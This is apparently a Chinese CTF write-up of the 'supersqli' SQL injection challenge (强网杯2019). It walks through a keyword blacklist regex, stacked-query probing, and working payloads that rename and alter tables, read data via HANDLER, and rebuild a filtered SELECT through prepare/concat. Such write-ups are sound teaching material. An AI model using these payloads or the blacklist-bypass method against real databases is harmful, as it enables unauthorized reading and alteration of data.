---
title: "【web】 强网杯2019 随便注"
date: 2026-12-16 09:37:00
tags:
  - CTF
  - SQL注入
  - 黑名单过滤
categories: buuctf-CTF-web
---

## 题目信息

- 题目名称：随便注（supersqli）
- 考点：堆叠注入、MySQL 多语句执行、黑名单过滤绕过、`rename` 改表、`HANDLER` 语句、SQL 注入闭合判断
- 过滤源码：
- 输入 ' union select 1#，返回黑名单过滤情况；

```php
return preg_match("/select|update|delete|drop|insert|where|\./i", $inject);
```

- 过滤规则：不区分大小写黑名单，拦截 `select`、`update`、`delete`、`drop`、`insert`、`where`、`.`
- 后端推测原始 SQL：

```sql
select * from words where id = '$inject';
```

- 后端特性：使用 `multi_query`，支持**堆叠注入（分号 `;` 执行多条 SQL）**

---

## 前置知识点

### 1. 字符型注入（单引号闭合）

输入 `'` 页面异常，说明参数值被单引号包裹，属于字符型注入。用 `'` 闭合原有引号，跳出原有字符串范围。

闭合骨架：

```sql
原有值'; 新SQL语句; --+
原有值'; 新SQL语句;#
```

### 2. 堆叠注入（Stacked Query）

MySQL 的 `multi_query` 支持一条请求里执行多条用 `;` 分隔的 SQL。

- 联合注入 `union select`：在**同一条查询**内拼接列
- 堆叠注入：**新开一条完全独立的 SQL**，可执行任意语句类型（DDL/DCL 均可）

限制：不是所有应用开启 `multi_query`，很多 PHP 接口（如 `mysqli_query` 单条执行）默认不支持。

### 3. MySQL 注释

| 注释符 | 说明 |
| --- | --- |
| `#` | 单行注释；**URL 中会被浏览器当作锚点截断**，须编码 `%23` 或改用 `-- ` |
| `-- ` | 标准 SQL 单行注释，`--` 后面必须跟空格 |
| `/* */` | 多行注释 |

### 4. 反引号 `` ` ``

MySQL 中表名、列名如果是纯数字或关键字，需要用反引号包裹，否则语法报错。例如 `` `1919810931114514` ``。

### 5. `alter table ... change`

```sql
alter table 表名 change 旧列名 新列名 数据类型;
```

作用：**同时修改列名和数据类型**；对比 `modify` 只能修改列类型，不能改名。

### 6. `HANDLER` 语句（MySQL 特有）

不需要 `select`，可以直接读取表数据，适合本题 `select` 被拦截的场景：

```sql
handler 表名 open;      -- 打开表
handler 表名 read first; -- 读取第一行
```

### 7. 黑名单绕过思路

不能使用被拦截关键字时，寻找**功能等价、不在黑名单里的语句**，而不是硬去绕 `select` 本身。

本题黑名单**没有拦截**的关键语句：`show`、`rename`、`alter`、`handler`。

### 8. sqlmap 局限性

sqlmap 大量 payload 依赖 `select`，面对这种精准黑名单会全部失效；对堆叠注入的识别能力也弱。这类 CTF 题**优先手工测试**，工具仅作辅助。

---

## 探测流程

### 步骤 1：判断注入类型

| 输入 | 现象 | 结论 |
| --- | --- | --- |
| `1'` | 页面异常 | 单引号字符型注入 |
| `1' and 1=2#` | 触发 WAF，返回过滤代码 | 拿到黑名单 |
| `1' union select 1,2#` | 同样被拦截 | 确认 `select` 被禁 |

### 步骤 2：测试堆叠注入是否可用

Payload：

```
1';show databases;#
```

拼接后后端实际执行的 SQL：

```sql
select * from words where id = '1';
show databases;
# '
```

成功返回数据库列表，证明**堆叠注入可用**。

### 步骤 3：查看当前库所有表

Payload：

```
1';show tables;#
```

结果一般两张表：

| 表名 | 说明 |
| --- | --- |
| `words` | 页面默认查询的表，结构 `id, data` |
| `` `1919810931114514` `` | 存放 flag 的表，只有一列 `flag` |

---

## 解法一：rename 改表名（预期解）

思路：页面只会查询 `words` 表并回显 `id` 字段，那就把环境"改造"成页面能查出 flag 的样子。

1. 把原来正常的 `words` 改名备份
2. 把 flag 数字表改名成 `words`
3. 将 flag 表里的 `flag` 列改成 `id`，适配页面查询逻辑（页面查的是 `id` 列）
4. 用 `or 1` 触发全表查询，页面输出 flag

Payload：

```
1';rename table `words` to `words_bak`;rename table `1919810931114514` to `words`;alter table `words` change `flag` `id` varchar(100);#
```

再输入：随便一个简单的万能注入即可返回表tables内容。

```
1' or 1#
```

页面回显 flag。

### 出题人思维复盘

这题是典型的"**限制查询原语 → 迫使你改造环境而非绕过过滤**"设计：

- 黑名单掐掉所有数据检索语句（`select`），但故意放行 DDL（`rename`/`alter`）和 `handler`
- 页面查询逻辑写死查 `words.id`，flag 却在另一个表另一个列 → 逼你把"数据搬家到查询路径上"
- 唯一通路不止一条（rename 与 handler 双解），属于给做题人留容错的设计

## 解法二：HANDLER 读取（优雅备选解）

不需要修改表结构，直接读取表内数据：

```
1';handler `1919810931114514` open;handler `1919810931114514` read first;#
```

- `open`：打开表
- `read first`：读取第一行（flag 表只有一行一列，读第一行即得 flag）

## 补充：预处理 prepare（备选，看环境）

部分版本环境会对 `set @a=...` + `prepare` 组合额外拦截，不作为优先解法。原理是用字符串拼接 + `prepare ... from @a` 构造出被过滤的 `select` 再执行：

```sql
1';set @sql=concat('sel','ect * from `1919810931114514`');prepare stmt from @sql;execute stmt;#
```

---

## 踩坑记录

1. **URL 中 `#` 被浏览器截断**（当作锚点不传给后端）→ 改用 `--`（`--` 后必须带空格）或 URL 编码 `%23`
2. **数字表名忘记加反引号** `` `1919810931114514` `` → SQL 语法报错
3. **直接 sqlmap 跑** → 大量 payload 带 `select` 被 WAF 拦截，误判不可注入；此类精准黑名单题先手工探测黑名单
4. **只改表名、不改列名** → 表虽然换成了 flag 表，但页面查询的 `id` 列不存在，flag 取不出来
5. **区分堆叠注入和联合注入**：union 是在同一条查询里拼结果列，堆叠是多条完全独立的语句；堆叠能做 DDL，union 不能

---

## 总结思考链

```text
单引号测试 → 字符型注入
      ↓
尝试 union 被拦截 → 拿到黑名单（select/update/delete/drop/insert/where/.）
      ↓
测试 `;` 堆叠（1';show databases;#）→ 确认 multi_query 开启
      ↓
寻找放行的语句：show 查库查表 → 发现 flag 表 `1919810931114514`
      ↓
选择方案：
  ① rename+alter 改表伪装，适配页面固定查询逻辑（预期解）
  ② handler 直接读取，改动最小（优雅解）
      ↓
获取 flag
```

**核心方法论**：攻击面不是"绕过过滤"，而是"找过滤没覆盖的等价能力"。`select` 被禁，但读数据的能力不止 `select` 一条路——`handler`、把表改造成页面会自动输出的形态，都是同一目标的降维实现。
